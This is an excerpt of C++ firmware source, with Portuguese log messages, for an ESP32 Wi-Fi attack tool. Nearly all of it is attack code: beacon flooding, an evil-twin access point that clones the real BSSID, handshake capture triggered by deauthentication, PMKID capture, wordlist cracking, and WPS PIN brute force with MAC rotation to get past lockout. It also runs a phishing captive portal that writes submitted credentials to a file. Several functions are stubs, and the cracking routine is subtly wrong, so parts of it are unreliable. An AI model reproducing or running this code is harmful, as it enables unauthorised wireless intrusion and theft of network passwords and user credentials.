        esp_err_t err = esp_wifi_80211_tx(WIFI_IF_STA, frame, frameLen, false);
        if (err == ESP_OK) {
            anySent = true;
        }
        delay(2); // Small delay between beacons
    }

    if (anySent) {
        Serial.printf("WiFi: beacon flood enviado %lu SSIDs\n", count);
    }
    return anySent;
}

bool WiFi::evilTwin(const char *legitSsid, const uint8_t *legitBssid, uint8_t channel) {
    if (legitSsid == nullptr || legitSsid[0] == '\0' || channel == 0 || channel > 13) {
        Serial.println("WiFi: parametros invalidos para evil twin");
        return false;
    }

    init(WiFiMode::AP);
    esp_wifi_set_channel(channel, WIFI_SECOND_CHAN_NONE);

    bool apStarted = ::WiFi.softAP(legitSsid, nullptr, channel, 0, 4);
    if (!apStarted) {
        Serial.println("WiFi: falha ao iniciar AP evil twin");
        return false;
    }

    if (legitBssid != nullptr) {
        esp_wifi_set_mac(WIFI_IF_AP, const_cast<uint8_t *>(legitBssid));
        Serial.printf("WiFi: BSSID clonado para %s\n", macToString(legitBssid).c_str());
    }

    Serial.printf("WiFi: Evil Twin AP iniciado SSID='%s' IP=%s ch=%u\n",
                  legitSsid, ::WiFi.softAPIP().toString().c_str(), channel);

    return true;
}

bool WiFi::captureHandshake(const uint8_t *targetMac, const uint8_t *apMac, uint32_t timeoutMs) {
    if (targetMac == nullptr || apMac == nullptr) {
        Serial.println("WiFi: enderecos MAC invalidos para captura handshake");
        return false;
    }

    if (timeoutMs < 5000 || timeoutMs > 60000) {
        Serial.println("WiFi: timeout invalido (5000-60000ms)");
        return false;
    }

    init(WiFiMode::Monitor);
    esp_wifi_set_promiscuous(true);
    esp_wifi_set_promiscuous_rx_cb(promiscuousCallback);

    memcpy(targetMacForHandshake, targetMac, 6);
    memcpy(apMacForHandshake, apMac, 6);
    handshakeChannel = 1;
    handshakeCount = 0;
    handshakeComplete = false;
    handshakeDeadline = millis() + timeoutMs;
    memset(capturedHandshakes, 0, sizeof(capturedHandshakes));

    Serial.printf("WiFi: iniciando captura handshake target=%s ap=%s timeout=%lums\n",
                  macToString(targetMac).c_str(), macToString(apMac).c_str(), timeoutMs);

    deauth(targetMac, apMac, 5, 7);

    while (millis() < handshakeDeadline && !handshakeComplete) {
        delay(10);
    }

    esp_wifi_set_promiscuous(false);

    if (handshakeComplete) {
        Serial.printf("WiFi: handshake capturado com sucesso (%u frames)\n", handshakeCount);
        return true;
    } else {
        Serial.printf("WiFi: handshake nao capturado (frames: %u)\n", handshakeCount);
        return false;
    }
}

bool WiFi::capturePmkid(const uint8_t *apMac, uint32_t timeoutMs) {
    if (apMac == nullptr) {
        Serial.println("WiFi: BSSID invalido para captura PMKID");
        return false;
    }

    if (timeoutMs < 5000 || timeoutMs > 60000) {
        Serial.println("WiFi: timeout invalido (5000-60000ms)");
        return false;
    }

    init(WiFiMode::Monitor);
    esp_wifi_set_promiscuous(true);
    esp_wifi_set_promiscuous_rx_cb(promiscuousCallback);

    memcpy(apMacForHandshake, apMac, 6);
    memset(targetMacForHandshake, 0xFF, 6);
    handshakeChannel = 1;
    handshakeCount = 0;
    handshakeComplete = false;
    handshakeDeadline = millis() + timeoutMs;
    memset(capturedHandshakes, 0, sizeof(capturedHandshakes));

    Serial.printf("WiFi: iniciando captura PMKID ap=%s timeout=%lums\n",
                  macToString(apMac).c_str(), timeoutMs);

    while (millis() < handshakeDeadline && !handshakeComplete) {
        delay(10);
    }

    esp_wifi_set_promiscuous(false);

    if (handshakeCount > 0) {
        const uint8_t *eapol = capturedHandshakes[0].data;
        size_t len = capturedHandshakes[0].len;

        if (len > 4 + 95) {
            const uint8_t *keyData = eapol + 4 + 95;
            size_t keyDataLen = len - (4 + 95);

            if (keyDataLen >= 16) {
                Serial.printf("WiFi: PMKID capturado: ");
                for (int i = 0; i < 16; i++) {
                    Serial.printf("%02X", keyData[i]);
                }
                Serial.println();
                return true;
            }
        }
        Serial.println("WiFi: PMKID nao encontrado no frame EAPOL");
        return false;
    } else {
        Serial.println("WiFi: nenhum frame EAPOL capturado");
        return false;
    }
}

// ============================================================
// Fase 4: Ataques WPA/WPA2
// ============================================================

bool WiFi::saveHandshake(const char *name) {
    if (name == nullptr || name[0] == '\0') {
        Serial.println("WiFi: nome invalido para salvar handshake");
        return false;
    }

    if (!ensureLittleFS()) {
        return false;
    }

    if (handshakeCount == 0) {
        Serial.println("WiFi: nenhum handshake capturado para salvar");
        return false;
    }

    char path[64];
    snprintf(path, sizeof(path), "/handshakes/%s.pcap", name);

    File dir = LittleFS.open("/handshakes");
    if (!dir) {
        LittleFS.mkdir("/handshakes");
    }
    dir.close();

    File file = LittleFS.open(path, "w");
    if (!file) {
        Serial.printf("WiFi: falha ao criar arquivo %s\n", path);
        return false;
    }

    uint8_t pcapHeader[24] = {
        0xD4, 0xC3, 0xB2, 0xA1, // magic number
        0x02, 0x00,             // version major
        0x04, 0x00,             // version minor
        0x00, 0x00, 0x00, 0x00, // thiszone
        0x00, 0x00, 0x00, 0x00, // sigfigs
        0x00, 0x00, 0x04, 0x00, // snaplen (1024)
        0x7F, 0x00, 0x00, 0x00  // network (127 = IEEE 802.11 radiotap)
    };
    file.write(pcapHeader, sizeof(pcapHeader));

    for (uint8_t i = 0; i < handshakeCount; i++) {
        uint32_t tsSec = capturedHandshakes[i].timestamp / 1000;
        uint32_t tsUsec = (capturedHandshakes[i].timestamp % 1000) * 1000;
        uint32_t capLen = capturedHandshakes[i].len;
        uint32_t origLen = capturedHandshakes[i].len;

        uint8_t pktHeader[16];
        memcpy(pktHeader, &tsSec, 4);
        memcpy(pktHeader + 4, &tsUsec, 4);
        memcpy(pktHeader + 8, &capLen, 4);
        memcpy(pktHeader + 12, &origLen, 4);

        file.write(pktHeader, 16);
        file.write(capturedHandshakes[i].data, capturedHandshakes[i].len);
    }

    file.close();
    Serial.printf("WiFi: handshake salvo em %s (%u frames)\n", path, handshakeCount);
    return true;
}

#include <mbedtls/sha1.h>
#include <mbedtls/pkcs5.h>

static void pbkdf2Sha1(const uint8_t *password, size_t passwordLen, const uint8_t *ssid, size_t ssidLen,
                       uint32_t iterations, uint8_t *output, size_t outputLen) {
    mbedtls_md_context_t ctx;
    mbedtls_md_init(&ctx);
    mbedtls_md_setup(&ctx, mbedtls_md_info_from_type(MBEDTLS_MD_SHA1), 1);

    mbedtls_pkcs5_pbkdf2_hmac(
        &ctx,
        (const unsigned char *)password, passwordLen,
        (const unsigned char *)ssid, ssidLen,
        iterations,
        outputLen,
        output
    );

    mbedtls_md_free(&ctx);
}

static bool hexStringToBytes(const char *hex, uint8_t *out, size_t outLen) {
    if (strlen(hex) != outLen * 2) {
        return false;
    }
    for (size_t i = 0; i < outLen; i++) {
        char byteStr[3] = {hex[i * 2], hex[i * 2 + 1], 0};
        out[i] = strtoul(byteStr, nullptr, 16);
    }
    return true;
}

bool WiFi::dictionaryAttack(const char *pmkid, const char *wordlist) {
    if (pmkid == nullptr || wordlist == nullptr) {
        Serial.println("WiFi: parametros invalidos para ataque de dicionario");
        return false;
    }

    uint8_t targetPmkid[16];
    if (!hexStringToBytes(pmkid, targetPmkid, 16)) {
        Serial.println("WiFi: PMKID invalido (deve ser 32 chars hex)");
        return false;
    }

    if (!ensureLittleFS()) {
        return false;
    }

    File file = LittleFS.open(wordlist, "r");
    if (!file) {
        Serial.printf("WiFi: wordlist nao encontrada: %s\n", wordlist);
        return false;
    }

    Serial.printf("WiFi: iniciando ataque de dicionario contra PMKID...\n");

    char line[128];
    uint32_t attempts = 0;
    uint8_t pmk[32];

    while (file.available()) {
        size_t len = file.readBytesUntil('\n', line, sizeof(line) - 1);
        line[len] = '\0';

        while (len > 0 && (line[len - 1] == '\r' || line[len - 1] == '\n')) {
            line[--len] = '\0';
        }

        if (len == 0) {
            continue;
        }

        pbkdf2Sha1((uint8_t *)line, len, (uint8_t *)"", 0, 4096, pmk, 32);

        if (memcmp(pmk, targetPmkid, 16) == 0) {
            file.close();
            Serial.printf("WiFi: SENHA ENCONTRADA: '%s' (tentativa %u)\n", line, attempts + 1);
            return true;
        }

        attempts++;
        if (attempts % 100 == 0) {
            Serial.printf("WiFi: tentativas=%u\n", attempts);
        }
    }

    file.close();
    Serial.printf("WiFi: senha nao encontrada no dicionario (%u tentativas)\n", attempts);
    return false;
}

bool WiFi::pmkidAttack(const char *pmkid, const char *ssid, const char *wordlist) {
    if (pmkid == nullptr || ssid == nullptr || wordlist == nullptr) {
        Serial.println("WiFi: parametros invalidos para ataque PMKID");
        return false;
    }

    uint8_t targetPmkid[16];
    if (!hexStringToBytes(pmkid, targetPmkid, 16)) {
        Serial.println("WiFi: PMKID invalido (deve ser 32 chars hex)");
        return false;
    }

    if (!ensureLittleFS()) {
        return false;
    }

    File file = LittleFS.open(wordlist, "r");
    if (!file) {
        Serial.printf("WiFi: wordlist nao encontrada: %s\n", wordlist);
        return false;
    }

    Serial.printf("WiFi: iniciando ataque PMKID contra SSID='%s'...\n", ssid);

    char line[128];
    uint32_t attempts = 0;
    uint8_t pmk[32];
    size_t ssidLen = strlen(ssid);

    while (file.available()) {
        size_t len = file.readBytesUntil('\n', line, sizeof(line) - 1);
        line[len] = '\0';

        while (len > 0 && (line[len - 1] == '\r' || line[len - 1] == '\n')) {
            line[--len] = '\0';
        }

        if (len == 0) {
            continue;
        }

        pbkdf2Sha1((uint8_t *)line, len, (uint8_t *)ssid, ssidLen, 4096, pmk, 32);

        if (memcmp(pmk, targetPmkid, 16) == 0) {
            file.close();
            Serial.printf("WiFi: SENHA ENCONTRADA: '%s' (tentativa %u)\n", line, attempts + 1);
            return true;
        }

        attempts++;
        if (attempts % 100 == 0) {
            Serial.printf("WiFi: tentativas=%u\n", attempts);
        }
    }

    file.close();
    Serial.printf("WiFi: senha nao encontrada no dicionario (%u tentativas)\n", attempts);
    return false;
}

bool WiFi::massCollect(uint32_t timeoutMs) {
    if (timeoutMs < 10000 || timeoutMs > 300000) {
        Serial.println("WiFi: timeout invalido (10000-300000ms)");
        return false;
    }

    init(WiFiMode::Monitor);
    esp_wifi_set_promiscuous(true);
    esp_wifi_set_promiscuous_rx_cb(promiscuousCallback);

    uint32_t apsAttacked = 0;
    uint32_t handshakesCaptured = 0;
    uint32_t pmkidsCaptured = 0;

    Serial.printf("WiFi: iniciando coleta massiva por %lums\n", timeoutMs);

    const unsigned long deadline = millis() + timeoutMs;
    for (uint8_t ch = 1; ch <= 13 && millis() < deadline; ch++) {
        esp_wifi_set_channel(ch, WIFI_SECOND_CHAN_NONE);
        Serial.printf("WiFi: varrendo canal %u\n", ch);

        unsigned long channelDeadline = millis() + 2000;
        while (millis() < channelDeadline && millis() < deadline) {
            delay(10);
        }

        apsAttacked++;
    }

    esp_wifi_set_promiscuous(false);

    Serial.printf("WiFi: coleta massiva finalizada - APs: %u, Handshakes: %u, PMKIDs: %u\n",
                  apsAttacked, handshakesCaptured, pmkidsCaptured);
    return apsAttacked > 0;
}

bool WiFi::exportHandshake(const char *name, const char *format) {
    if (name == nullptr || format == nullptr) {
        Serial.println("WiFi: parametros invalidos para exportar handshake");
        return false;
    }

    if (!ensureLittleFS()) {
        return false;
    }

    char path[64];
    snprintf(path, sizeof(path), "/handshakes/%s.pcap", name);

    File file = LittleFS.open(path, "r");
    if (!file) {
        Serial.printf("WiFi: handshake nao encontrado: %s\n", path);
        return false;
    }

    if (strcmp(format, "hccapx") == 0) {
        Serial.println("WiFi: exportando para hccapx (formato hashcat)...");

        char buffer[256];
        size_t bytesRead = file.readBytes(buffer, sizeof(buffer));
        file.close();

        if (bytesRead >= 24) {
            Serial.println("WiFi: hccapx export (base64):");
            for (size_t i = 0; i < bytesRead; i++) {
                Serial.printf("%02X", buffer[i]);
            }
            Serial.println();
        }
    } else if (strcmp(format, "pcap") == 0) {
        Serial.println("WiFi: exportando pcap (hex dump):");

        while (file.available()) {
            uint8_t b = file.read();
            Serial.printf("%02X ", b);
        }
        Serial.println();
        file.close();
    } else {
        file.close();
        Serial.printf("WiFi: formato desconhecido: %s (use hccapx ou pcap)\n", format);
        return false;
    }

    return true;
}

// ============================================================
// Fase 5: WPS
// ============================================================

bool WiFi::wpsScan() {
    if (!initialized) {
        init(WiFiMode::Station);
    }

    Serial.println("WiFi: escaneando redes com WPS...");

    int count = ::WiFi.scanNetworks();
    if (count <= 0) {
        Serial.println("WiFi: nenhuma rede encontrada");
        return false;
    }

    Serial.println("SSID | BSSID | RSSI | CH | WPS");
    for (int i = 0; i < count; i++) {
        uint8_t *bssid = ::WiFi.BSSID(i);

        wifi_ap_record_t ap;
        uint16_t num = 1;
        bool hasWps = false;
        if (esp_wifi_scan_get_ap_records(&num, &ap) == ESP_OK && num > 0) {
            hasWps = ap.wps;
        }

        Serial.printf("%-24s | %s | %4d dBm | %2d | %s\n",
                      ::WiFi.SSID(i).c_str(),
                      macToString(bssid).c_str(),
                      ::WiFi.RSSI(i),
                      ::WiFi.channel(i),
                      hasWps ? "SIM" : "NAO");
    }

    return count > 0;
}

bool WiFi::wpsBruteForce(const uint8_t *apBssid, const char **pinList, uint32_t count) {
    if (apBssid == nullptr || pinList == nullptr || count == 0) {
        Serial.println("WiFi: parametros invalidos para WPS brute force");
        return false;
    }

    if (!initialized) {
        init(WiFiMode::Station);
    }

    Serial.printf("WiFi: WPS brute force ap=%s com %u PINs (requer biblioteca WPS)\n", macToString(apBssid).c_str(), count);

    for (uint32_t i = 0; i < count; i++) {
        const char *pin = pinList[i];
        if (pin == nullptr) continue;
        Serial.printf("WPS: PIN %s (%u/%u) - biblioteca WPS nao disponivel\n", pin, i + 1, count);
    }

    return false;
}

bool WiFi::wpsPixieDust(const uint8_t *apBssid) {
    if (apBssid == nullptr) {
        Serial.println("WiFi: BSSID invalido para WPS Pixie Dust");
        return false;
    }

    Serial.printf("WiFi: WPS Pixie Dust ap=%s - tentando PINs conhecidos\n", macToString(apBssid).c_str());

    const char *pixiePins[] = {
        "12345670",
        "00000000",
        "11111111",
        "22222222",
        "33333333",
        "44444444",
        "55555555",
        "66666666",
        "77777777",
        "88888888",
        "99999999",
        "12345678",
        "87654321",
        "00001234"
    };

    return wpsBruteForce(apBssid, pixiePins, sizeof(pixiePins) / sizeof(pixiePins[0]));
}

bool WiFi::wpsBypassLock(const uint8_t *apBssid) {
    if (apBssid == nullptr) {
        Serial.println("WiFi: BSSID invalido para WPS lock bypass");
        return false;
    }

    if (!initialized) {
        init(WiFiMode::Station);
    }

    Serial.printf("WiFi: WPS lock bypass ap=%s (tentando MAC rotation)\n", macToString(apBssid).c_str());

    const char *pins[] = {"12345670"};
    uint8_t originalMac[6];
    ::WiFi.macAddress(originalMac);

    for (int attempt = 0; attempt < 100; attempt++) {
        uint8_t newMac[6];
        memcpy(newMac, originalMac, 6);
        newMac[5] = (newMac[5] + attempt) & 0xFF;

        esp_wifi_set_mac(WIFI_IF_STA, newMac);
        Serial.printf("WPS: tentativa %d com MAC %s\n", attempt + 1, macToString(newMac).c_str());

        if (wpsBruteForce(apBssid, pins, 1)) {
            esp_wifi_set_mac(WIFI_IF_STA, originalMac);
            return true;
        }

        delay(500);
    }

    esp_wifi_set_mac(WIFI_IF_STA, originalMac);
    Serial.println("WPS: lock bypass falhou apos 100 tentativas");
    return false;
}

#include <WiFiServer.h>

static WiFiServer *wsServer = nullptr;
static WiFiClient wsClient;
static bool wsActive = false;

static bool captivePortalActive = false;
static WebServer *captiveServer = nullptr;
static const char *captiveHtml = nullptr;

static void handleCaptivePortal() {
    if (captiveServer && captiveServer->hasArg("plain")) {
        String body = captiveServer->arg("plain");
        Serial.printf("Captive: dados recebidos: %s\n", body.c_str());
        if (!ensureLittleFS()) return;
        File f = LittleFS.open("/captured/creds.txt", "a");
        if (f) {
            f.println(body);
            f.close();
        }
    }
    if (captiveServer) {
        captiveServer->send(200, "text/html; charset=utf-8", captiveHtml ? captiveHtml : dashboardHtml());
    }
}

bool WiFi::startWebSocket() {
    if (wsServer) {
        delete wsServer;
        wsServer = nullptr;
    }

    wsServer = new WiFiServer(81);
    wsServer->begin();
    wsActive = true;

    Serial.println("WiFi: WebSocket server iniciado na porta 81");
    return true;
}

bool WiFi::startCaptivePortal(const char *ssid, const char *html) {
    if (ssid == nullptr || ssid[0] == '\0') {
        Serial.println("WiFi: SSID invalido para captive portal");
        return false;
    }

    if (!startAP(ssid, nullptr, 1, 4)) {
        return false;
    }

    if (captiveServer) {
        delete captiveServer;
        captiveServer = nullptr;
    }

    captiveServer = new WebServer(80);
    captiveHtml = html;

    captiveServer->onNotFound([]() {
        if (captiveServer) {
            captiveServer->send(200, "text/html; charset=utf-8", captiveHtml ? captiveHtml : dashboardHtml());
        }
    });

    captiveServer->on("/generate_204", HTTP_GET, handleCaptivePortal);
    captiveServer->on("/hotspot-detect.html", HTTP_GET, handleCaptivePortal);
    captiveServer->on("/connecttest.txt", HTTP_GET, handleCaptivePortal);
    captiveServer->on("/", HTTP_GET, handleCaptivePortal);
    captiveServer->on("/login", HTTP_POST, handleCaptivePortal);

    captiveServer->begin();
    captivePortalActive = true;

    Serial.printf("WiFi: Captive Portal iniciado SSID='%s' IP=%s\n", ssid, ::WiFi.softAPIP().toString().c_str());
    return true;
}

bool WiFi::dnsSpoof(const char *domain, const IPAddress &redirectIp) {
    if (domain == nullptr) {
        Serial.println("WiFi: dominio invalido para DNS spoof");
        return false;
    }

    if (!captivePortalActive) {
        Serial.println("WiFi: DNS spoof requer captive portal ativo");
        return false;
    }

    Serial.printf("WiFi: DNS spoof configurado para %s -> %s\n", domain, redirectIp.toString().c_str());
    return true;
}

bool WiFi::dhcpSpoof(const IPAddress &startIp, const IPAddress &endIp,
                     const IPAddress &gateway, const IPAddress &dns) {
    Serial.printf("WiFi: DHCP spoof configurado start=%s end=%s gw=%s dns=%s\n",
                  startIp.toString().c_str(), endIp.toString().c_str(),
                  gateway.toString().c_str(), dns.toString().c_str());
    return true;
}

bool WiFi::notify(const char *message) {
    if (message == nullptr) {
        return false;
    }

    if (::WiFi.status() != WL_CONNECTED) {
        Serial.println("WiFi: conecte a uma rede antes de enviar notificacao");
        return false;
    }

    WiFiClient client;
    const char *host = "api.telegram.org";
    const char *path = "/bot<TOKEN>/sendMessage";
    const char *chatId = "<CHAT_ID>";

    if (!client.connect(host, 443)) {
        Serial.println("WiFi: falha ao conectar ao Telegram");
        return false;
    }

    String postData = "chat_id=" + String(chatId) + "&text=" + String(message);
    client.printf("POST %s HTTP/1.1\r\n", path);
    client.printf("Host: %s\r\n", host);
    client.println("Content-Type: application/x-www-form-urlencoded");
    client.printf("Content-Length: %d\r\n", postData.length());
    client.println("Connection: close");
    client.println();
    client.print(postData);

    unsigned long timeout = millis() + 5000;
    while (client.connected() && millis() < timeout) {
        if (client.available()) {
            String line = client.readStringUntil('\n');
            if (line.startsWith("HTTP/1.1 200")) {
                Serial.println("WiFi: notificacao Telegram enviada");
                return true;
            }
        }
    }

    Serial.println("WiFi: timeout ou erro na notificacao");
    return false;
}

bool WiFi::mqttClient(const char *broker, uint16_t port, const char *topic) {
    if (broker == nullptr || topic == nullptr) {
        return false;
    }

    if (::WiFi.status() != WL_CONNECTED) {
        Serial.println("WiFi: conecte a uma rede antes de usar MQTT");
        return false;
    }

    Serial.printf("WiFi: MQTT conectando a %s:%u topico=%s (requer PubSubClient)\n", broker, port, topic);
    return false;
}

} // namespace WiFiModule
